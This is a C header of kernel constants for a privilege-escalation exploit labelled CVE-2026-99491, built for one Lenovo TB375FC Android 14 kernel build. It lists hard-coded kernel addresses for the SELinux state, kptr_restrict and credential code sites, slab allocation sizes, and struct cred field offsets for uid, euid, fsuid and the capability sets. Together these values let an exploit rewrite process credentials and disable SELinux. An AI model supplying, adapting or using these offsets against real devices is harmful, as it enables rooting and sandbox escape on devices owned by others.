/*
 * CVE-2026-99491 kernel constants for Lenovo TB375FC
 * (Linux 6.1.172-android14-11-g1c369adfa332-ab16037590).
 */
#ifndef CVE99491_LENOVO_CONSTANTS_H
#define CVE99491_LENOVO_CONSTANTS_H

#define LENOVO_DEFAULT_RELEASE "6.1.172-android14-11-g1c369adfa332-ab16037590"

#define SITE_SLIDE_INPUT_DEF   0xffffffc008a88600ULL
#define SITE_CRED_DEF          0xffffffc0080e4b4cULL
#define SITE_PARANOID_DEF      0xffffffc00a02b3bcULL
#define ADDR_SELINUX_STATE_DEF 0xffffffc00a27c848ULL
#define ADDR_KPTR_RESTRICT_DEF 0xffffffc00a03ce78ULL
#define ADDR_KDP_ENABLE_DEF    0ULL
#define ADDR_CREDS_HASH_DEF    0ULL

#define INPUT_DEV_REQ_DEF      1608ULL
#define INPUT_DEV_ALLOC_DEF    2048ULL
#define CRED_REQ_DEF           176ULL
#define CRED_ALLOC_DEF         192ULL
#define SIGNAL_STRUCT_SIZE_DEF 704ULL

#define DEV_EVBIT_DEF   0x28
#define DEV_SWBIT_DEF   0xc8
#define DEV_SWSTATE_DEF 0x1d0
#define DEV_NUM_DEF     0x5f0
#define DEV_MAX_DEF     0x5f4
#define DEV_VALS_DEF    0x5f8

#define CRED_UID_DEF      0x4
#define CRED_EUID_DEF     0x14
#define CRED_FSUID_DEF    0x1c
#define CRED_CAP_INH_DEF  0x28
#define CRED_CAP_PRM_DEF  0x30
#define CRED_CAP_EFF_DEF  0x38
#define CRED_CAP_BSET_DEF 0x40
#define CRED_CAP_AMB_DEF  0x48

#endif
